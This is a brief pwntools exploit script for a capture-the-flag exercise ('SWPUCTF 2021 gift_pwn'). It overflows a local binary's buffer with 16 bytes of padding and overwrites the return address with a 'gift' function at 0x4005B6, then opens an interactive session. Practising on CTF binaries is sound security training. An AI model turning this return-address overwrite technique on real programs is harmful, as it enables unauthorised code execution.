from pwn import *

context(log_level = 'debug')
file_ = r"E:\ctf\pwn\[SWPUCTF 2021 新生赛]gift_pwn\附件"
q = process(file_)

# gift	.text	00000000004005B6	00000020	00000008		R	.	.	.	.	.	B	T	.	.
payload = b'a' * 16 + p64(0x4005B6)

q.sendline(payload)
q.interactive()